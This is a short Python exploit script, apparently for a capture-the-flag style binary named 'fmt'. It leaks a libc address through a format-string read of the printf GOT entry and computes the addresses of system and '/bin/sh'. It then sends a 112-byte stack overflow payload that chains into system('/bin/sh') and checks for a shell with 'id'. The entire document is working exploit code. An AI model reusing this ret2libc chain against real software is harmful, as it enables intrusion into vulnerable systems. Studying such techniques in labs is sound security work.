#!/usr/bin/env python3
import subprocess, struct, sys, time, os

p32 = lambda x: struct.pack("<I", x)
PRINTF_GOT = 0x804c004
PRINTF_OFF = 0x5c440
SYSTEM_OFF = 0x53d20
BINSH_OFF  = 0x1cb167

pr = subprocess.Popen([b"./fmt"], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                      stderr=subprocess.STDOUT)
pr.stdin.write(p32(PRINTF_GOT) + b"%7$s\n"); pr.stdin.flush()
buf=b""
while b"Overflow> " not in buf:
    c=pr.stdout.read(1)
    if not c: break
    buf+=c
i=buf.find(b"Leak> ")
raw=buf[i+10:i+14]
leaked=struct.unpack("<I",raw)[0]
libc=leaked-PRINTF_OFF
system=libc+SYSTEM_OFF
binsh=libc+BINSH_OFF
print("leak=%08x libc=%08x system=%08x binsh=%08x"%(leaked,libc,system,binsh))

payload=b"A"*112+p32(system)+p32(0xdeadbeef)+p32(binsh)
pr.stdin.write(payload+b"\n"); pr.stdin.flush()
time.sleep(0.5)
print("poll after overflow:", pr.poll())
try:
    pr.stdin.write(b"id\necho MARK_OK\n"); pr.stdin.flush()
except BrokenPipeError as e:
    print("broken pipe", e)
time.sleep(0.5)
print("poll after id:", pr.poll())
try:
    pr.stdin.close()
except Exception: pass
out=pr.stdout.read()
print("OUT=",repr(out))
print("rc=",pr.wait())
